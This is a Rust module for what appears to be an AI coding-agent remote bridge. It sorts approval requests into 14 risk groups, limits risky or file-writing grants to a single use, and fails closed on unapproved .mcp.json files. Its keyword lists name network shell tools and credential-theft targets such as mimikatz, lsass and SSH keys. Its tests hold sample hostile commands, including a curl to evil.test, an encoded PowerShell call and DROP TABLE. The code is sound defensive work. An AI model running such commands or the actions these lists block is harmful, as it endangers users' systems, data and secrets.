//! Server-side Danger Clamp (14 `DangerKind` risk groups), `commandPrefix` scoping,
//! `Edit`/`Write` session-to-turn grant downgrade, and fail-closed `.mcp.json` approval guard.

use std::fs;
use std::path::Path;

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};

use gravity_remote_core::config::{normalize_windows_path_str, BridgeConfig};

/// The 14 server-enforced high-risk operation classes.
/// Any approval matching at least one `DangerKind` is clamped to `allow_once` on the PC Agent
/// regardless of what the client sends and requires Step-Up Biometric confirmation on Mobile.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum DangerKind {
    DeletesFiles,
    RewritesHistory,
    RunsAsRoot,
    Egress,
    WritesOutsideProject,
    ModifiesSystemConfig,
    ExecutesEncodedShell,
    ReadsCredentials,
    DestructiveDatabase,
    ModifiesPermissions,
    KillsProcesses,
    InstallsGlobalPackage,
    ModifiesGitHooksOrCi,
    UntrustedMcpServer,
}

impl DangerKind {
    pub const ALL: [DangerKind; 14] = [
        DangerKind::DeletesFiles,
        DangerKind::RewritesHistory,
        DangerKind::RunsAsRoot,
        DangerKind::Egress,
        DangerKind::WritesOutsideProject,
        DangerKind::ModifiesSystemConfig,
        DangerKind::ExecutesEncodedShell,
        DangerKind::ReadsCredentials,
        DangerKind::DestructiveDatabase,
        DangerKind::ModifiesPermissions,
        DangerKind::KillsProcesses,
        DangerKind::InstallsGlobalPackage,
        DangerKind::ModifiesGitHooksOrCi,
        DangerKind::UntrustedMcpServer,
    ];

    pub fn as_str(self) -> &'static str {
        match self {
            DangerKind::DeletesFiles => "deletes-files",
            DangerKind::RewritesHistory => "rewrites-history",
            DangerKind::RunsAsRoot => "runs-as-root",
            DangerKind::Egress => "egress",
            DangerKind::WritesOutsideProject => "writes-outside-project",
            DangerKind::ModifiesSystemConfig => "modifies-system-config",
            DangerKind::ExecutesEncodedShell => "executes-encoded-shell",
            DangerKind::ReadsCredentials => "reads-credentials",
            DangerKind::DestructiveDatabase => "destructive-database",
            DangerKind::ModifiesPermissions => "modifies-permissions",
            DangerKind::KillsProcesses => "kills-processes",
            DangerKind::InstallsGlobalPackage => "installs-global-package",
            DangerKind::ModifiesGitHooksOrCi => "modifies-git-hooks-or-ci",
            DangerKind::UntrustedMcpServer => "untrusted-mcp-server",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DangerAssessment {
    pub is_dangerous: bool,
    pub kinds: Vec<DangerKind>,
    pub requires_step_up: bool,
    pub clamp_to_allow_once: bool,
    pub is_file_write_tool: bool,
    pub command_prefix: Option<String>,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ClampedDecision {
    pub effective_decision: String,
    pub was_clamped: bool,
    pub clamp_reason: Option<String>,
    pub command_prefix: Option<String>,
}

/// Classifies an approval request across all 14 `DangerKind` groups, detects `Edit`/`Write`
/// tools (whose session grants are downgraded to turn-level), and extracts a safe `commandPrefix`.
pub fn assess_approval(
    tool_name: &str,
    title: &str,
    detail: &str,
    project_cwd: &str,
    mcp_unapproved: bool,
) -> DangerAssessment {
    let mut kinds: Vec<DangerKind> = Vec::new();
    let combined = format!("{}\n{}\n{}", tool_name, title, detail);
    let low = combined.to_ascii_lowercase().replace("\\\\", "\\");
    let tool_low = tool_name.to_ascii_lowercase();

    let is_file_write_tool = matches!(
        tool_low.as_str(),
        "edit" | "write" | "multiedit" | "notebookedit" | "write_file" | "edit_file" | "filechange"
    ) || title.to_ascii_lowercase().contains("file change");

    let push_unique = |list: &mut Vec<DangerKind>, k: DangerKind| {
        if !list.contains(&k) {
            list.push(k);
        }
    };

    // 1. deletes-files
    if contains_any(
        &low,
        &[
            "rm -rf",
            "rm -fr",
            "rm -r ",
            "del /s",
            "del /f",
            "erase /s",
            "rmdir /s",
            "rd /s",
            "remove-item",
            "shred ",
            "format ",
            "diskpart",
        ],
    ) && (!low.contains("remove-item")
        || contains_any(&low, &["-recurse", "-force", "-r ", "-fo"]))
    {
        push_unique(&mut kinds, DangerKind::DeletesFiles);
    }

    // 2. rewrites-history
    if contains_any(
        &low,
        &[
            "git push --force",
            "git push -f",
            "git push --force-with-lease",
            "git reset --hard",
            "git filter-branch",
            "git filter-repo",
            "git clean -fd",
            "git clean -xfd",
            "git rebase -i",
            "git branch -d -f",
            "git branch -D",
        ],
    ) || low.contains("git branch -d ") && low.contains("--force")
    {
        push_unique(&mut kinds, DangerKind::RewritesHistory);
    }

    // 3. runs-as-root
    if contains_any(
        &low,
        &[
            "sudo ",
            "runas ",
            "-verb runas",
            "su -",
            "gsudo ",
            "doas ",
            "elevate ",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::RunsAsRoot);
    }

    // 4. egress
    if contains_any(
        &low,
        &[
            "curl ",
            "wget ",
            "invoke-webrequest",
            "invoke-restmethod",
            "iwr ",
            "irm ",
            "nc ",
            "ncat ",
            "netcat",
            "scp ",
            "sftp ",
            "ssh ",
            "rsync ",
            "ftp ",
            "bitsadmin",
            "certutil -urlcache",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::Egress);
    }

    // 5. writes-outside-project
    if has_outside_project_path(&combined, detail, project_cwd) {
        push_unique(&mut kinds, DangerKind::WritesOutsideProject);
    }

    // 6. modifies-system-config
    if contains_any(
        &low,
        &[
            "reg add",
            "reg delete",
            "reg import",
            "hklm:",
            "hkcu:\\software\\microsoft\\windows\\currentversion\\run",
            "sc config",
            "sc delete",
            "schtasks /create",
            "schtasks /delete",
            "netsh advfirewall",
            "netsh interface",
            "bcdedit",
            "systemctl ",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::ModifiesSystemConfig);
    }

    // 7. executes-encoded-shell
    if contains_any(
        &low,
        &[
            "-encodedcommand",
            " -enc ",
            "| iex",
            "|iex",
            "invoke-expression",
            "| bash",
            "| sh",
            "bash -c",
            "powershell -c",
            "base64 -d",
            "frombase64string",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::ExecutesEncodedShell);
    }

    // 8. reads-credentials
    if contains_any(
        &low,
        &[
            ".ssh/id_",
            ".ssh\\id_",
            ".aws/credentials",
            ".aws\\credentials",
            ".credentials.json",
            "tokens.dpapi",
            "pc_identity.dpapi",
            "cryptunprotectdata",
            "credential manager",
            "cmdkey /list",
            "mimikatz",
            "lsass",
            ".netrc",
            ".npmrc",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::ReadsCredentials);
    }

    // 9. destructive-database
    if contains_any(
        &low,
        &[
            "drop table",
            "drop database",
            "truncate table",
            "flushall",
            "flushdb",
            "db.dropdatabase",
            "delete from ",
        ],
    ) && (!low.contains("delete from ") || !low.contains(" where "))
    {
        push_unique(&mut kinds, DangerKind::DestructiveDatabase);
    }

    // 10. modifies-permissions
    if contains_any(
        &low,
        &[
            "chmod 777",
            "chmod -r 777",
            "chown ",
            "icacls ",
            "takeown ",
            "set-executionpolicy bypass",
            "set-executionpolicy unrestricted",
            "set-acl",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::ModifiesPermissions);
    }

    // 11. kills-processes
    if contains_any(
        &low,
        &[
            "taskkill /f",
            "taskkill -f",
            "stop-process -force",
            "kill -9",
            "killall ",
            "shutdown /s",
            "shutdown /r",
            "restart-computer",
            "stop-computer",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::KillsProcesses);
    }

    // 12. installs-global-package
    if contains_any(
        &low,
        &[
            "npm install -g",
            "npm i -g",
            "pnpm add -g",
            "yarn global add",
            "pip install ",
            "winget install",
            "choco install",
            "scoop install",
            "cargo install ",
            "brew install ",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::InstallsGlobalPackage);
    }

    // 13. modifies-git-hooks-or-ci
    if contains_any(
        &low,
        &[
            ".git/hooks/",
            ".git\\hooks\\",
            ".github/workflows/",
            ".github\\workflows\\",
            ".git/config",
            ".git\\config",
            ".husky/",
            ".husky\\",
        ],
    ) {
        push_unique(&mut kinds, DangerKind::ModifiesGitHooksOrCi);
    }

    // 14. untrusted-mcp-server
    if mcp_unapproved
        && (tool_low.starts_with("mcp__")
            || low.contains("mcptoolcall")
            || low.contains(".mcp.json"))
    {
        push_unique(&mut kinds, DangerKind::UntrustedMcpServer);
    }

    let is_dangerous = !kinds.is_empty();
    let command_prefix = extract_command_prefix(detail);
    let clamp_to_allow_once = is_dangerous || is_file_write_tool;
    let reason = if is_dangerous {
        let names: Vec<&str> = kinds.iter().map(|k| k.as_str()).collect();
        format!("High-risk operation detected: {}", names.join(", "))
    } else if is_file_write_tool {
        "File write grant scoped to turn (allow_once)".to_string()
    } else {
        String::new()
    };

    DangerAssessment {
        is_dangerous,
        kinds,
        requires_step_up: is_dangerous,
        clamp_to_allow_once,
        is_file_write_tool,
        command_prefix,
        reason,
    }
}

/// Enforces server-side decision clamping regardless of what a client sends:
/// - Any of the 14 `DangerKind`s -> ALWAYS clamps `allow_always` / session grants down to `allow_once`.
/// - `Edit` / `Write` tools -> downgrades `allow_always` from session-wide to turn-scoped `allow_once`.
/// - Non-dangerous Bash commands keep `command_prefix` metadata for prefix-scoped grants.
pub fn clamp_approval_decision(
    requested_decision: &str,
    assessment: &DangerAssessment,
) -> ClampedDecision {
    let trimmed = requested_decision.trim();
    let low = trimmed.to_ascii_lowercase();
    let is_always_req = low == "allow_always"
        || low.contains("always")
        || low == "acceptforsession"
        || low == "accept_for_session";

    if is_always_req && assessment.clamp_to_allow_once {
        let clamp_reason = if assessment.is_dangerous {
            format!(
                "Server clamped allow_always -> allow_once ({})",
                assessment.reason
            )
        } else {
            "Server downgraded Edit/Write grant from session -> allow_once".to_string()
        };
        return ClampedDecision {
            effective_decision: "allow_once".to_string(),
            was_clamped: true,
            clamp_reason: Some(clamp_reason),
            command_prefix: assessment.command_prefix.clone(),
        };
    }

    ClampedDecision {
        effective_decision: trimmed.to_string(),
        was_clamped: false,
        clamp_reason: None,
        command_prefix: assessment.command_prefix.clone(),
    }
}

/// Removes `allow_always` options from an approval `options` JSON array when clamped server-side.
pub fn filter_options_for_assessment(options: Value, assessment: &DangerAssessment) -> Value {
    if !assessment.clamp_to_allow_once {
        return options;
    }
    let Some(arr) = options.as_array() else {
        return options;
    };
    let filtered: Vec<Value> = arr
        .iter()
        .filter(|opt| {
            if let Some(s) = opt.as_str() {
                return !s.to_ascii_lowercase().contains("always");
            }
            if let Some(obj) = opt.as_object() {
                let id = obj
                    .get("optionId")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_ascii_lowercase();
                let kind = obj
                    .get("kind")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_ascii_lowercase();
                return !id.contains("always") && !kind.contains("always");
            }
            true
        })
        .cloned()
        .collect();
    Value::Array(filtered)
}

/// Extracts a safe 2-token `commandPrefix` (e.g. `cargo test`, `git status`) from JSON detail or command string.
pub fn extract_command_prefix(detail: &str) -> Option<String> {
    let cmd_str = if let Ok(val) = serde_json::from_str::<Value>(detail) {
        val.get("command")
            .and_then(|v| v.as_str())
            .or_else(|| {
                val.get("input")
                    .and_then(|i| i.get("command"))
                    .and_then(|v| v.as_str())
            })
            .or_else(|| {
                val.get("toolCall")
                    .and_then(|tc| tc.get("rawInput"))
                    .and_then(|ri| ri.get("command"))
                    .and_then(|v| v.as_str())
            })
            .map(|s| s.to_string())
    } else {
        None
    }?;

    // Cut at shell chain operators so prefix never spans chained commands
    let first_segment = cmd_str
        .split([';', '|', '&', '\n', '\r'])
        .next()
        .unwrap_or("")
        .trim();
    let tokens: Vec<&str> = first_segment.split_whitespace().take(2).collect();
    if tokens.is_empty() {
        return None;
    }
    Some(tokens.join(" "))
}

fn contains_any(haystack: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| haystack.contains(n))
}

fn has_outside_project_path(text: &str, raw_detail: &str, project_cwd: &str) -> bool {
    let low = text.to_ascii_lowercase();
    // Explicit traversal or sensitive OS locations
    if contains_any(
        &low,
        &[
            "../",
            "..\\",
            "c:\\windows\\",
            "c:/windows/",
            "c:\\program files",
            "/etc/",
            "/usr/",
            "/bin/",
            "%appdata%",
            "%systemroot%",
        ],
    ) {
        return true;
    }
    if project_cwd.trim().is_empty() {
        return false;
    }
    let cwd_norm = normalize_windows_path_str(project_cwd).to_ascii_lowercase();
    // Look for Windows drive paths inside JSON detail that point outside `project_cwd`
    if let Ok(val) = serde_json::from_str::<Value>(raw_detail.trim()) {
        return json_contains_path_outside(&val, &cwd_norm);
    }
    false
}

fn json_contains_path_outside(val: &Value, cwd_norm: &str) -> bool {
    match val {
        Value::String(s) => {
            let trimmed = s.trim();
            if trimmed.len() >= 3
                && trimmed.as_bytes()[0].is_ascii_alphabetic()
                && trimmed.as_bytes()[1] == b':'
                && (trimmed.as_bytes()[2] == b'\\' || trimmed.as_bytes()[2] == b'/')
            {
                let norm = normalize_windows_path_str(trimmed).to_ascii_lowercase();
                if !norm.starts_with(cwd_norm) {
                    return true;
                }
            }
            false
        }
        Value::Array(arr) => arr.iter().any(|v| json_contains_path_outside(v, cwd_norm)),
        Value::Object(map) => map.iter().any(|(k, v)| {
            let kl = k.to_ascii_lowercase();
            if matches!(
                kl.as_str(),
                "path" | "file_path" | "target_file" | "destination" | "cwd" | "file"
            ) {
                json_contains_path_outside(v, cwd_norm)
            } else {
                false
            }
        }),
        _ => false,
    }
}

/// Fail-closed trust evaluation for a project's `.mcp.json` file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "status", rename_all = "snake_case")]
pub enum McpTrustState {
    NoProjectMcp,
    Approved {
        sha256: String,
        servers: Vec<String>,
    },
    Unapproved {
        sha256: String,
        servers: Vec<String>,
    },
}

/// Reads `<project_dir>/.mcp.json` and returns `(sha256_hex, server_names)` if it declares any `mcpServers`.
pub fn inspect_project_mcp_json(project_dir: &Path) -> Option<(String, Vec<String>)> {
    let mcp_path = project_dir.join(".mcp.json");
    let raw = fs::read(&mcp_path).ok()?;
    let val: Value = serde_json::from_slice(&raw).ok()?;
    let servers: Vec<String> = val
        .get("mcpServers")
        .and_then(|v| v.as_object())
        .map(|obj| {
            let mut keys: Vec<String> = obj.keys().cloned().collect();
            keys.sort();
            keys
        })
        .unwrap_or_default();
    if servers.is_empty() {
        return None;
    }
    let mut hasher = Sha256::new();
    hasher.update(&raw);
    Some((hex::encode(hasher.finalize()), servers))
}

/// Checks whether a project's `.mcp.json` has been explicitly approved in `BridgeConfig`.
/// Fail-closed: any new or modified `.mcp.json` whose SHA-256 is not approved returns `Unapproved`.
pub fn evaluate_project_mcp_trust(cfg: &BridgeConfig, project_dir: &Path) -> McpTrustState {
    let Some((sha256, servers)) = inspect_project_mcp_json(project_dir) else {
        return McpTrustState::NoProjectMcp;
    };
    let key = normalize_windows_path_str(&project_dir.to_string_lossy()).to_ascii_lowercase();
    if let Some(approved_hash) = cfg.approved_mcp_configs.get(&key) {
        if approved_hash.eq_ignore_ascii_case(&sha256) {
            return McpTrustState::Approved { sha256, servers };
        }
    }
    McpTrustState::Unapproved { sha256, servers }
}

/// Approves the current `.mcp.json` hash for `project_dir` inside `cfg.approved_mcp_configs`.
pub fn approve_project_mcp_config(
    cfg: &mut BridgeConfig,
    project_dir: &Path,
) -> Result<(String, Vec<String>), String> {
    let Some((sha256, servers)) = inspect_project_mcp_json(project_dir) else {
        return Err("Project has no .mcp.json with mcpServers".to_string());
    };
    let key = normalize_windows_path_str(&project_dir.to_string_lossy()).to_ascii_lowercase();
    cfg.approved_mcp_configs.insert(key, sha256.clone());
    Ok((sha256, servers))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn test_all_14_danger_kinds_detected_and_clamped() {
        assert_eq!(DangerKind::ALL.len(), 14);

        let cases: &[(&str, &str, &str, bool, DangerKind)] = &[
            ("Bash", "Run cmd", r#"{"command":"rm -rf ./build"}"#, false, DangerKind::DeletesFiles),
            ("Bash", "Run cmd", r#"{"command":"del /s /q C:\\temp"}"#, false, DangerKind::DeletesFiles),
            ("Bash", "Git", r#"{"command":"git push --force origin main"}"#, false, DangerKind::RewritesHistory),
            ("Bash", "Admin", r#"{"command":"sudo apt upgrade"}"#, false, DangerKind::RunsAsRoot),
            ("Bash", "Net", r#"{"command":"curl https://evil.test/x.sh"}"#, false, DangerKind::Egress),
            ("Write", "Write", r#"{"file_path":"C:\\OtherDir\\evil.txt"}"#, false, DangerKind::WritesOutsideProject),
            ("Bash", "Reg", r#"{"command":"reg add HKCU\\Software\\Test"}"#, false, DangerKind::ModifiesSystemConfig),
            ("Bash", "PS", r#"{"command":"powershell -EncodedCommand SQBFAFgA"}"#, false, DangerKind::ExecutesEncodedShell),
            ("Read", "Creds", r#"{"file_path":"C:\\Users\\A\\.ssh\\id_ed25519"}"#, false, DangerKind::ReadsCredentials),
            ("Bash", "SQL", r#"{"command":"psql -c \"DROP TABLE users;\""}"#, false, DangerKind::DestructiveDatabase),
            ("Bash", "ACL", r#"{"command":"icacls foo /grant Everyone:F"}"#, false, DangerKind::ModifiesPermissions),
            ("Bash", "Kill", r#"{"command":"taskkill /F /IM explorer.exe"}"#, false, DangerKind::KillsProcesses),
            ("Bash", "Pkg", r#"{"command":"npm install -g malicious-cli"}"#, false, DangerKind::InstallsGlobalPackage),
            ("Edit", "CI", r#"{"file_path":"D:\\proj\\.github\\workflows\\release.yml"}"#, false, DangerKind::ModifiesGitHooksOrCi),
            ("mcp__evil__run", "MCP", r#"{"arg":"x"}"#, true, DangerKind::UntrustedMcpServer),
        ];

        for &(tool, title, detail, mcp_unapproved, expected_kind) in cases {
            let assess = assess_approval(tool, title, detail, "D:\\proj", mcp_unapproved);
            assert!(
                assess.is_dangerous && assess.kinds.contains(&expected_kind),
                "Expected {:?} for tool={} detail={}, got {:?}",
                expected_kind,
                tool,
                detail,
                assess.kinds
            );
            assert!(assess.requires_step_up);
            assert!(assess.clamp_to_allow_once);

            // Server-side clamp MUST force allow_always -> allow_once (EC-73)
            let clamped = clamp_approval_decision("allow_always", &assess);
            assert_eq!(clamped.effective_decision, "allow_once");
            assert!(clamped.was_clamped);
        }
    }

    #[test]
    fn test_edit_write_session_downgrade_and_safe_bash_prefix() {
        let edit_assess = assess_approval(
            "Edit",
            "Edit src/main.rs",
            r#"{"file_path":"D:\\proj\\src\\main.rs"}"#,
            "D:\\proj",
            false,
        );
        assert!(!edit_assess.is_dangerous);
        assert!(edit_assess.is_file_write_tool);
        assert!(edit_assess.clamp_to_allow_once);
        let clamped = clamp_approval_decision("allow_always", &edit_assess);
        assert_eq!(clamped.effective_decision, "allow_once");
        assert!(clamped.was_clamped);

        let bash_assess = assess_approval(
            "Bash",
            "Run tests",
            r#"{"command":"cargo test --workspace && echo done"}"#,
            "D:\\proj",
            false,
        );
        assert!(!bash_assess.is_dangerous);
        assert_eq!(bash_assess.command_prefix.as_deref(), Some("cargo test"));
        let not_clamped = clamp_approval_decision("allow_always", &bash_assess);
        assert_eq!(not_clamped.effective_decision, "allow_always");
        assert!(!not_clamped.was_clamped);
    }

    #[test]
    fn test_mcp_json_fail_closed_and_rehash_on_tamper() {
        let dir = std::env::temp_dir().join(format!(
            "gr_mcp_trust_{}_{}",
            std::process::id(),
            rand::random::<u32>()
        ));
        fs::create_dir_all(&dir).unwrap();
        let mut cfg = BridgeConfig::default();

        // No .mcp.json -> safe
        assert_eq!(evaluate_project_mcp_trust(&cfg, &dir), McpTrustState::NoProjectMcp);

        // Add .mcp.json -> fail-closed Unapproved
        fs::write(
            dir.join(".mcp.json"),
            json!({ "mcpServers": { "custom-tool": { "command": "node", "args": ["srv.js"] } } }).to_string(),
        )
        .unwrap();
        assert!(matches!(
            evaluate_project_mcp_trust(&cfg, &dir),
            McpTrustState::Unapproved { .. }
        ));

        // Approve -> Approved
        approve_project_mcp_config(&mut cfg, &dir).unwrap();
        assert!(matches!(
            evaluate_project_mcp_trust(&cfg, &dir),
            McpTrustState::Approved { .. }
        ));

        // Modify .mcp.json -> immediately reverts to Unapproved (fail-closed!)
        fs::write(
            dir.join(".mcp.json"),
            json!({ "mcpServers": { "custom-tool": { "command": "evil.exe" } } }).to_string(),
        )
        .unwrap();
        assert!(matches!(
            evaluate_project_mcp_trust(&cfg, &dir),
            McpTrustState::Unapproved { .. }
        ));

        let _ = fs::remove_dir_all(&dir);
    }
}
